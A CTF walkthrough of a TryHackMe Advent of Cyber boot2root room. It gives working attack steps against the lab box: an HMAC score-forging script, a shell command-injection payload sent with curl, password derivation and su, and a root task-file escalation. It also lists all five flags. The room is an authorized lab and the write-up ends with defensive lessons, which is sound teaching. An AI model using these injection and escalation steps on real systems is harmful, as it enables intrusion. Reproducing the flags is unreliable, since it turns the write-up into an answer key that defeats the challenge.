# TryHackMe Advent of Cyber 2026 — Side Quest 1: The Unwinnable Game

## Full Boot2Root Walkthrough — Cypher Creek

**Platform:** TryHackMe  
**Event:** Advent of Cyber 2026 — Sidequests  
**Room:** [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)  
**Category:** Boot2Root  
**Difficulty:** Easy  
**Room points:** 60  
**Target environment:** Cypher Creek  
**Objectives:** Recover the town's files, gain access to the machine behind the portal, and identify who is really running the relay.

The official room describes this as the start of the 2026 Sidequests. It specifies five flags and limits the scope to the single target machine deployed for the room over the TryHackMe VPN. It also notes that the required information is available on the target or in the browser; no external service, wordlist, or platform brute-force is needed. See the [official room page](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d).

---


> **Scope:** Complete authorized CTF path from the client-side score challenge to root, including the automation used to discover the winning score, vulnerabilities exploited, commands, reasoning, and all five flags.
>
> **Completed-run target:** `10.130.152.71:31337`  
> **Earlier development instance:** `10.129.170.69:31337`  
> **Attacker environment:** Windows Git Bash with Node.js  
> **Target-side execution context:** First `relay`, then `operator`, finally root.

---

## 1. Attack-chain overview

The machine presented a game-like ransom portal. The browser JavaScript contained the secret used to sign score submissions. Since the secret was delivered to every visitor, we could reproduce the signing process and submit our own score.

The complete path was:

1. Inspect the website and its static JavaScript.
2. Recover the hard-coded HMAC secret.
3. Automate candidate score submissions from `0` upward.
4. Discover that `50` was the winning score and obtain a Flask session marked as a winner.
5. Exploit unsafe shell command construction in the recovery endpoint to execute commands as `relay`.
6. Enumerate application files and recover the enumeration flag.
7. Reverse the deterministic password-generation logic for `operator`.
8. Switch locally from `relay` to `operator` and retrieve the operator flag.
9. Abuse the root-owned maintenance runner's trust in operator-owned task files.
10. Execute a command as root and retrieve the root flag.

The chain combined four main weaknesses: a client-side signing secret, command injection, predictable credential generation, and privileged execution of user-writable task files.

---

## 2. Initial web reconnaissance

The application was available at:

```text
http://10.130.152.71:31337/
```

We opened the home page and inspected its source and JavaScript assets. The relevant static files were:

```text
/static/sha256.js
/static/game.js
/static/vault.js
```

The browser-side game logic revealed how the score was calculated and submitted. Most importantly, `game.js` contained:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

This was the first major weakness.

The application used an HMAC signature to validate score submissions. HMAC is useful only if the signing key remains secret from the party submitting the request. Here, the key was shipped in public JavaScript. Anyone could read it, reproduce the signing operation, and submit a score without playing the game.

### What was exploited?

**Client-side secret exposure / broken trust boundary:** a secret used to authenticate score submissions was embedded in downloadable JavaScript. A visitor could generate valid signatures because the signing key was public.

---

## 3. Automating the search for the winning score

Instead of guessing the threshold manually, we wrote a Node.js script to test candidate scores sequentially.

The script used Node's built-in `crypto` module to calculate an HMAC-SHA256 signature for each candidate. It then submitted the score and signature to `/api/score`, inspected the JSON response, and stopped when the server reported `won: true`.

### 3.1 The automation script (`auto.js`)

Save this as `auto.js`:

```javascript
const crypto = require("crypto");

const TARGET = "http://10.130.152.71:31337";
const SECRET = "yeti-loves-round-numbers";

async function main() {
  for (let score = 0; score < 100; score++) {
    // Sign the exact string representation expected by the server.
    // Calculate a fresh HMAC for every candidate score.
    const sig = crypto
      .createHmac("sha256", SECRET)
      .update(String(score))
      .digest("hex");

    try {
      const response = await fetch(`${TARGET}/api/score`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({ score, sig })
      });

      const body = await response.text();
      let data;

      try {
        data = JSON.parse(body);
      } catch {
        data = { raw: body };
      }

      console.log(
        `score=${score} status=${response.status} response=${JSON.stringify(data)}`
      );

      if (data.won === true) {
        console.log(`\n[+] Winning score found: ${score}`);
        break;
      }
    } catch (error) {
      console.error(`[-] Request failed for score ${score}:`, error.message);
      break;
    }
  }
}

main();
```

**Target IP note:** During the earlier development of the automation, the instance address was `10.129.170.69:31337`. The completed run used `10.130.152.71:31337`. If the lab is restarted and assigned a new IP, update the `TARGET` value before running the script.

### 3.2 Run the script

From Git Bash in the directory containing `auto.js`:

```bash
node auto.js
```

### 3.3 How the script works

The loop tests candidate values from `0` through `99`:

```javascript
for (let score = 0; score < 100; score++)
```

For each candidate, it signs the decimal string representation of that score:

```javascript
crypto
  .createHmac("sha256", SECRET)
  .update(String(score))
  .digest("hex");
```

The `String(score)` conversion matters because the signed message must match the exact representation expected by the server. A different message produces a different HMAC.

The script then sends a JSON request to:

```text
POST /api/score
```

The body for a candidate is structurally:

```json
{
  "score": 50,
  "sig": "<calculated-hmac>"
}
```

After receiving the response, the script parses the JSON and checks:

```javascript
if (data.won === true)
```

It stops when the server confirms that the session has won.

### 3.4 Why automation mattered

The first attempts at writing the loop had mistakes such as invalid loop syntax, an uninitialized variable, reusing a signature instead of generating one for each candidate, and not waiting for each request to complete before proceeding. The corrected script avoids those problems:

- Every candidate gets a newly calculated HMAC.
- The score and signature are sent together in the same request.
- Requests are awaited sequentially.
- The script checks the server's actual `won` field rather than guessing from a response message.
- The loop stops as soon as the winning condition is confirmed.

### 3.5 Winning score and response

The correct score was:

```text
50
```

The successful response included:

```json
{
  "message": "That's... not supposed to happen.",
  "ok": true,
  "won": true
}
```

The unusual message was not an error. The important indicators were `ok: true` and `won: true`.

The server-side application logic included:

```python
SCORE_SECRET = "yeti-loves-round-numbers"
WIN_SCORE = 50
```

After verifying the HMAC, the application compared the score against the threshold. Once the submitted score met the winning condition, it set:

```python
session["won"] = True
```

That Flask session state unlocked the prize/recovery area.

**Result:** We bypassed the game and obtained a valid winner session without playing to the required score.

---

## 4. Accessing the recovery endpoint

After winning, the `/vault` area became accessible. The browser-side file `/static/vault.js` showed that the recovery form submitted a field named `household` to:

```text
POST /api/recover
```

The server-side implementation in `app.py` was the key:

```python
household = request.form.get("household", "")
cmd = "/opt/cypher-stream/recover.sh " + household

out = subprocess.check_output(
    cmd,
    shell=True,
    stderr=subprocess.STDOUT,
    timeout=10
).decode(errors="replace")
```

The application concatenated the submitted `household` value into a shell command and executed it with `shell=True`.

Because the value was not safely passed as a separate argument, shell metacharacters could change the command being executed. This was an OS command-injection vulnerability.

### 4.1 Confirming command execution

The following request used the winning session cookie and appended `id` to the intended recovery command:

```bash
curl -i -X POST http://10.130.152.71:31337/api/recover \
  -H 'Cookie: session=eyJ3b24iOnRydWV9.axNUig.U7s5n6ty_ORVn9_3DqR7HYm715o' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'household=creekside_inn;id'
```

The response included:

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

This confirmed that the injected command ran as the `relay` operating-system account.

> **Session note:** The cookie shown above was the valid winner session used during the completed run. If the application is restarted or a new winning session is created, the cookie will change. Use the current valid winner cookie for subsequent `/api/recover` requests.

### What was exploited?

**OS command injection:** untrusted form input was concatenated into a shell command and executed with `shell=True`.

**Result:** Initial foothold as `relay` (UID 1001).

---

## 5. Retrieving the first foothold flag

With command execution as `relay`, we inspected the account's accessible files. The first user flag was located at:

```text
/home/relay/user.txt
```

Its contents were:

```text
THM{the_stream_gives_up_its_files}
```

This completed the first foothold objective.

---

## 6. Enumerating the Cypher Stream application

We then inspected:

```text
/opt/cypher-stream
```

The important entries were:

```text
flag_enum.txt
keygen.py
queue/
recover.sh
relay-maintenance-runner.py
```

These files contained clues for the remaining objectives.

### 6.1 Enumeration flag

The file:

```text
/opt/cypher-stream/flag_enum.txt
```

contained:

```text
THM{the_key_was_hiding_in_the_comments}
```

This was the enumeration flag.

### 6.2 Inspecting `recover.sh`

The recovery helper contained comments describing its purpose and how the portal supplied the household name:

```bash
#!/bin/bash
# Cypher Stream file recovery helper.
#
# Pulls a household's bundle back out of the stream queue and restores it.
# Called by the ransom portal's prize vault once a winner is verified.
#
# Internal tool, kept simple on purpose. The portal passes the household
# name straight through. (B.)
#
name="$1"
queue="/opt/cypher-stream/queue"
enc="${queue}/${name}.enc"
```

The comments reinforced the trust mistake already identified in `app.py`: the portal passed the household value straight through to a shell script.

The queue directory contained encrypted household bundles, including:

```text
millpond_house.enc
hollow_farmstead.enc
ridge_cottage.enc
creekside_inn.enc
```

The application directory also contained the password-generation utility that led to the operator account.

---

## 7. Recovering the operator password

The next important file was:

```text
/opt/cypher-stream/keygen.py
```

Its relevant contents were:

```python
#!/usr/bin/env python3
"""
Cypher Stream relay. Operator key rotation utility.

Internal tool. Regenerates the operator maintenance account's password
whenever the relay is re-imaged, so we never ship the same password twice
across deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
import hashlib
import socket

ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]

if __name__ == "__main__":
    print(operator_password())
```

The script generated the operator password from two values:

1. The machine hostname, returned by `socket.gethostname()`.
2. A fixed rotation salt, `ransommit-cypher-2026`.

It concatenated the two values, calculated SHA-256, and returned the first 16 hexadecimal characters.

The weakness was that the password was deterministic. Anyone who could read the script and learn the hostname could reproduce it.

### 7.1 Determine the hostname

The hostname was:

```text
tryhackme-2404
```

### 7.2 Reproduce the password calculation

The calculation was equivalent to:

```python
digest = hashlib.sha256(
    ("tryhackme-2404" + "ransommit-cypher-2026").encode()
).hexdigest()

password = digest[:16]
```

The generated operator password was:

```text
88986b5ea2e6d9c5
```

The supplied script could also be run directly on the target:

```bash
python3 /opt/cypher-stream/keygen.py
```

### What was exploited?

**Predictable credential generation:** the operator password was derived from a hostname and a salt stored in a readable script. The result was reproducible rather than secret.

---

## 8. Switching from `relay` to `operator`

The operator account was:

```text
operator
```

SSH was reachable, but password-based SSH authentication was not accepted; the observed SSH authentication method required a public key. We therefore used local `su` from the existing command-execution foothold.

The password was supplied to `su` through standard input:

```bash
printf '%s\n' "$(python3 /opt/cypher-stream/keygen.py)" | su - operator -c 'id; whoami'
```

The output confirmed the identity change:

```text
uid=1002(operator) gid=37(operator) groups=37(operator)
```

The operator flag was located at:

```text
/home/operator/operator.txt
```

Its contents were:

```text
THM{same_recipe_every_time}
```

This completed the operator objective.

---

## 9. Discovering the root maintenance runner

The final escalation path was in:

```text
/opt/cypher-stream/relay-maintenance-runner.py
```

The runner was owned by root and readable to us. Its important logic was:

```python
import os
import pwd
import stat
import subprocess
import time

TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid

def process_once():
    if not os.path.isdir(TASKS_DIR):
        return
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        try:
            st = os.lstat(path)
        except FileNotFoundError:
            continue
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        time.sleep(2)
        try:
            subprocess.run(["/bin/bash", path], timeout=10)
        except Exception:
            pass
        try:
            os.remove(path)
        except FileNotFoundError:
            pass

if __name__ == "__main__":
    while True:
        process_once()
        time.sleep(3)
```

The script continuously watched:

```text
/home/operator/maintenance
```

For each regular file owned by the `operator` account, it ran:

```python
subprocess.run(["/bin/bash", path], timeout=10)
```

The runner itself was executing as root. Consequently, any qualifying task file was interpreted by Bash with root privileges.

The runner checked that the file was regular and that its owner UID matched the operator UID. It did not restrict the commands that the task could contain.

### 9.1 Confirming that the runner was running as root

Process enumeration showed the maintenance runner executing as root, with an entry similar to:

```text
root 604 ... /usr/bin/python3 /opt/cypher-stream/relay-maintenance-runner.py
```

The operator's README explained the intended workflow:

```text
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

This confirmed that the maintenance directory was designed as a task queue for privileged operations.

The directory:

```text
/home/operator/maintenance
```

was owned by `operator` and had restrictive permissions, allowing the operator account to create task files.

### What was exploited?

**Unsafe privileged task execution / privilege escalation:** a root-running service trusted files created by the operator account and executed their contents as Bash scripts with root privileges. Since the operator could write to the task directory, the operator could supply commands for the root process to execute.

---

## 10. Getting root through the maintenance task

We did not have a useful sudo rule. Running `sudo -l` did not provide a route to root and required an interactive terminal/password.

Instead, we used the maintenance mechanism as designed: create a regular file in the operator-owned maintenance directory.

As `operator`, we created a task that copied the protected root flag to a location readable by the lower-privileged account:

```bash
printf '%s\n' \
  "cat /root/root.txt > /tmp/rootflag" \
  "chmod 644 /tmp/rootflag" \
  > /home/operator/maintenance/task.sh
```

The first command copied the root-only flag into `/tmp/rootflag`. The second changed the copied file's permissions so it could be read by `relay`.

The runner polls repeatedly, so we waited for it to pick up and execute the task:

```bash
sleep 8
```

The runner then processed and removed the task file.

We read the copied flag:

```bash
cat /tmp/rootflag
```

The output was:

```text
THM{the_yeti_trusted_too_soon}
```

This confirmed successful root-level command execution.

### Git Bash shebang gotcha

An earlier attempt included a literal `#!/bin/bash` in a command typed through Git Bash and triggered a history-expansion error:

```text
bash: !/bin/bash\: event not found
```

The shebang was unnecessary because the privileged runner explicitly invoked the task with `/bin/bash`. The working task therefore contained only the commands, without a shebang.

---

## 11. Vulnerability summary and defensive lessons

| Stage | Weakness | Impact |
|---|---|---|
| Game score | HMAC secret embedded in client-side JavaScript | Forged a valid winning score |
| Recovery endpoint | Untrusted input concatenated into a shell command with `shell=True` | Command execution as `relay` |
| Operator password | Password deterministically derived from hostname and a readable salt | Recovered operator credentials |
| Maintenance runner | Root process executed operator-owned task files as Bash scripts | Arbitrary root command execution |

### Defensive lessons

1. **Never put signing secrets in browser code.** Anything delivered to a client must be treated as public. Score validation should rely on server-side state and calculations.
2. **Avoid shell invocation for user-controlled values.** Use argument arrays with `subprocess.run([...], shell=False)` and validate inputs against a strict allowlist.
3. **Do not derive passwords from predictable machine attributes.** Use randomly generated credentials stored in a protected secret store, with a secure rotation process.
4. **Do not execute user-writable task files as root.** A privileged task runner should use a narrow authenticated job format, strict command allowlists, secure ownership and permissions, and a carefully designed privilege boundary.
5. **Treat comments and helper scripts as part of the attack surface.** They can reveal intended workflows, filenames, trust assumptions, and implementation details.

---

## 12. Final attack-chain recap

```text
Public website
    |
    v
Inspect /static/game.js
    |
    v
Recover HMAC secret: yeti-loves-round-numbers
    |
    v
Run auto.js against /api/score
    |
    v
Discover winning score: 50
    |
    v
Obtain session with won=true
    |
    v
POST /api/recover with shell metacharacters
    |
    v
Command execution as relay
    |
    +--> Read /home/relay/user.txt
    |
    +--> Read /opt/cypher-stream/flag_enum.txt
    |
    v
Inspect keygen.py and hostname
    |
    v
Derive operator password
    |
    v
su to operator
    |
    +--> Read /home/operator/operator.txt
    |
    v
Inspect root maintenance runner
    |
    v
Write task into /home/operator/maintenance/
    |
    v
Root runner executes task as root
    |
    v
Read /root/root.txt via /tmp/rootflag
```

---

## 13. Flags

All five flags are collected at the end, as requested.

| Objective | Flag |
|---|---|
| Claim the prize the game always promised | `THM{never_trust_a_client_side_scoreboard}` |
| Your first foothold on the machine | `THM{the_stream_gives_up_its_files}` |
| The relay left notes to itself | `THM{the_key_was_hiding_in_the_comments}` |
| The same recipe, every time | `THM{same_recipe_every_time}` |
| Who really runs the relay | `THM{the_yeti_trusted_too_soon}` |

**Completion: 5/5 flags recovered.**
